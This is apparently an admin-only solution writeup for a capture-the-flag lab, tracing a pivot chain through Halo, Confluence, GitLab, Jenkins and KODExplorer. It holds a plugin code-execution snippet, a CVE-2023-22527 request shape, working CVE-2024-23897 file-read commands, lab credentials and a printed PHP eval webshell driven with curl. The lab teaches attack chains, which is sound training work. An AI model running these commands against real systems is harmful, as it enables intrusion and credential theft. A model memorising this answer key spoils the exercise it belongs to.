# range-6 — 管理员 Writeup / 参考题解（仅管理端可见）



> 赛题 ID：`range-6` · 来源文件：`writeup.md`

> 安全策略：本文件仅限管理端审计与出题校准使用，严格隔离，永不下发至选手侧 Portal。



---

<!-- source: writeup.md -->

# Range-6 Attack Chain Writeup

## 0. Scope

This writeup describes the intended Range-6 attack path in English, based on `solution/solution.md`, `README.md`, and the current Docker Compose topology. It is written as an attacker-side guide for the lab. It includes the important commands, payload shapes, and reasoning, but it does not duplicate every full exploit implementation.

The attacker is outside the Compose environment. Internal services should be reached through compromised hosts or pivots, not through Docker management commands.

## 1. Topology Summary

Range-6 has three Docker networks:

| Network | Purpose |
|---|---|
| `public_network` | Initial attacker-facing segment |
| `sub_network_1` | First internal segment with Confluence and its database |
| `sub_network_2` | GitLab, Jenkins, and KODExplorer segment |

Main pivot hosts:

- `1_halo`: `public_network` `.10` and `sub_network_1` `.10`
- `3_confluence`: `sub_network_1` `.30` and `sub_network_2` `.30`

Main attack path:

```text
External Attacker
  -> 1_halo
  -> 3_confluence
  -> 4_gitlab
  -> 5_jenkins
  -> 6_kod
```

The high-level goal is to move from the public Halo service into the two internal networks, obtain execution or file-read evidence on the in-chain hosts, and place the expected marker files.

## 2. Target Map

| Service | Position | Vulnerability |
|---|---|---|
| `1_halo` | public `.10`, sub1 `.10` | Halo 2.24.2 weak administrator credentials plus authenticated plugin upload/code execution |
| `3_confluence` | sub1 `.30`, sub2 `.30` | Confluence 8.5.3 CVE-2023-22527 unauthenticated template injection / OGNL RCE |
| `4_gitlab` | sub2 `.40` | Internal repository information disclosure for the KODExplorer backdoor |
| `5_jenkins` | sub2 `.50` | Jenkins 2.441 CVE-2024-23897 CLI arbitrary file read |
| `6_kod` | sub2 `.60` | KODExplorer hardcoded PHP webshell/backdoor |

Non-vulnerable or distraction services include `2_drawio`, `3_confluence_db`, and the `.170+` decoy containers.

## 3. Initial Compromise: Halo Admin and Plugin RCE

The public entry point is `1_halo`:

```text
http://${PUBLIC_NET}.10:8090/
```

Halo is not used through a public CVE in this lab. The intended issue is a self-designed weak administrator credential combined with authenticated plugin upload/code execution.

Administrator credentials:

```text
admin / qwerty
```

After logging in to the Halo administrator console, upload and enable a malicious plugin. The plugin can execute a command from a static initializer or another plugin lifecycle hook.

A minimal payload concept is:

```java
static {
    Runtime.getRuntime().exec(new String[] {
        "sh", "-c", "touch /root/range6_root_shell_marker"
    });
}
```

For an interactive shell, replace the marker command with a reverse shell command and use placeholders rather than hard-coded infrastructure:

```text
ATTACKER_IP=<your listener IP>
ATTACKER_PORT=<your listener port>
```

A successful Halo compromise gives command execution inside `1_halo`. In this lab the expected evidence is the root marker:

```bash
touch /root/range6_root_shell_marker
```

After this stage, `1_halo` can be used as the pivot into `sub_network_1`.

## 4. Pivot to Confluence

From the Halo foothold, enumerate `sub_network_1`. The Confluence target is reachable at:

```text
${SUB_NET_1}.30:8090
```

The Confluence container is multi-homed:

- `${SUB_NET_1}.30`
- `${SUB_NET_2}.30`

This makes Confluence the bridge from `sub_network_1` into `sub_network_2` after it is compromised.

## 5. Confluence CVE-2023-22527 RCE

`3_confluence` runs `vulhub/confluence:8.5.3`, which is vulnerable to CVE-2023-22527. The issue is an unauthenticated template/OGNL execution path exposed through Confluence template endpoints.

The target endpoint is:

```text
http://${SUB_NET_1}.30:8090/template/aui/text-inline.vm
```

The payload shape is a form body that causes Confluence to evaluate an OGNL expression and call a command execution helper. For a simple command test, the command can be `id`. For marker placement, use:

```bash
touch /root/range6_root_shell_marker
```

Conceptual request shape:

```http
POST /template/aui/text-inline.vm HTTP/1.1
Host: ${SUB_NET_1}.30:8090
Content-Type: application/x-www-form-urlencoded

label=<encoded OGNL expression>&x=<command expression running "id">
```

When using a public CVE-2023-22527 proof of concept, set the command to create the Confluence root marker:

```bash
touch /root/range6_root_shell_marker
```

After Confluence command execution is established, use this host as the pivot into `sub_network_2`.

## 6. GitLab Credentials from Confluence and Repository Clue

`4_gitlab` is reachable from the Confluence pivot at:

```text
${SUB_NET_2}.40:80
```

Before moving to KODExplorer, use the compromised `3_confluence` host for data discovery. Confluence is not only a pivot into `sub_network_2`; its local configuration and backing content store contain internal operational notes.

One practical route is to read the Confluence database connection details from the application home:

```text
/var/atlassian/application-data/confluence/confluence.cfg.xml
```

The file points Confluence at the internal PostgreSQL service:

```text
jdbc:postgresql://db:5432/confluence
postgres / postgres
```

Use that access path from the Confluence foothold to inspect or export Confluence page content, then search for GitLab-related terms such as `gitlab`, `4_gitlab`, `Alice`, `password`, and `kod`. The intended leaked GitLab credential is:

```text
alice / b9mV2NEk0lMfVu96Szln
```

Log in to GitLab with the leaked `alice` account. This service is not the main code-execution target; its role is information disclosure. It contains a preseeded project with the KODExplorer source code:

```text
http://${SUB_NET_2}.40/Alice/kod
```

If command-line Git access is available through the pivot, the same repository can be cloned with:

```bash
git clone "http://alice:b9mV2NEk0lMfVu96Szln@${SUB_NET_2}.40/Alice/kod.git"
```

Inspect the source tree for unusual controller paths or direct PHP evaluation sinks:

```bash
rg -n 'eval\(\$_POST|pass|7IBW9YdblNiUXJfWPePP|AYhnL1EJlNMC88v0XM6o' kod
```

The important backdoor file in the repository is:

```text
app/controller/7IBW9YdblNiUXJfWPePP/AYhnL1EJlNMC88v0XM6o.php
```

Its content is:

```php
<?php @eval($_POST["pass"]);?>
```

This source review tells you both the KODExplorer URL path and the POST parameter name needed in the final stage.

## 7. Jenkins CVE-2024-23897 File Read

`5_jenkins` is reachable on `sub_network_2`:

```text
${SUB_NET_2}.50:8080
```

It runs Jenkins 2.441, which is vulnerable to CVE-2024-23897. Jenkins CLI argument parsing expands arguments beginning with `@` as file paths, allowing arbitrary file read through CLI commands.

Download the Jenkins CLI client from the target:

```bash
curl -sS -o jenkins-cli.jar \
  "http://${SUB_NET_2}.50:8080/jnlpJars/jenkins-cli.jar"
```

Read a basic file:

```bash
java -jar jenkins-cli.jar \
  -s "http://${SUB_NET_2}.50:8080/" \
  -http connect-node "@/etc/passwd"
```

For verifier progress, read the lab verifier file:

```bash
java -jar jenkins-cli.jar \
  -s "http://${SUB_NET_2}.50:8080/" \
  -http connect-node "@/verifier"
```

The `5_jenkins` container monitors reads of `/verifier`. When the CLI exploit opens that file, the container creates:

```text
/tmp/file_read_marker
```

This is the marker checked by `scripts/verify.sh`.

## 8. KODExplorer Hardcoded Webshell

`6_kod` is reachable on `sub_network_2`:

```text
${SUB_NET_2}.60:80
```

The KODExplorer source tree contains the backdoor identified from GitLab:

```text
/var/www/html/app/controller/7IBW9YdblNiUXJfWPePP/AYhnL1EJlNMC88v0XM6o.php
```

The corresponding URL path is:

```text
http://${SUB_NET_2}.60/app/controller/7IBW9YdblNiUXJfWPePP/AYhnL1EJlNMC88v0XM6o.php
```

The backdoor evaluates PHP code supplied through the `pass` POST parameter. Execute a simple command:

```bash
curl -sS \
  -X POST \
  --data-urlencode 'pass=system("id");' \
  "http://${SUB_NET_2}.60/app/controller/7IBW9YdblNiUXJfWPePP/AYhnL1EJlNMC88v0XM6o.php"
```

Create the user marker:

```bash
curl -sS \
  -X POST \
  --data-urlencode 'pass=system("touch /tmp/range6_user_shell_marker");' \
  "http://${SUB_NET_2}.60/app/controller/7IBW9YdblNiUXJfWPePP/AYhnL1EJlNMC88v0XM6o.php"
```

This stage demonstrates a hardcoded webshell/backdoor rather than a public KODExplorer CVE.

## 9. Verification

Range-6 uses marker files instead of flags.

Expected markers:

| Stage | Service | Marker |
|---|---|---|
| Halo root shell | `1_halo` | `/root/range6_root_shell_marker` |
| Confluence root shell | `3_confluence` | `/root/range6_root_shell_marker` |
| Jenkins file read | `5_jenkins` | `/tmp/file_read_marker` |
| KODExplorer user shell | `6_kod` | `/tmp/range6_user_shell_marker` |

Check progress from the host:

```bash
scripts/verify.sh --progress
```

Print the marker contract:

```bash
scripts/verify.sh --instructions
```

## 10. Attack Chain Review

The chain is dependency-driven:

- Halo is the only intended public entry point.
- Halo provides the first foothold and the pivot into `sub_network_1`.
- Confluence provides unauthenticated RCE, the pivot into `sub_network_2`, and the data-discovery path to the GitLab credentials.
- Authenticated GitLab access exposes the KODExplorer source code and reveals the backdoor location and parameter.
- Jenkins demonstrates arbitrary file read rather than shell execution.
- KODExplorer demonstrates the risk of hardcoded webshells in application source trees.

The core lesson is that weak credentials, exposed administrative extension mechanisms, vulnerable internal services, and leaked repository contents can combine into a complete post-exploitation path across segmented networks.
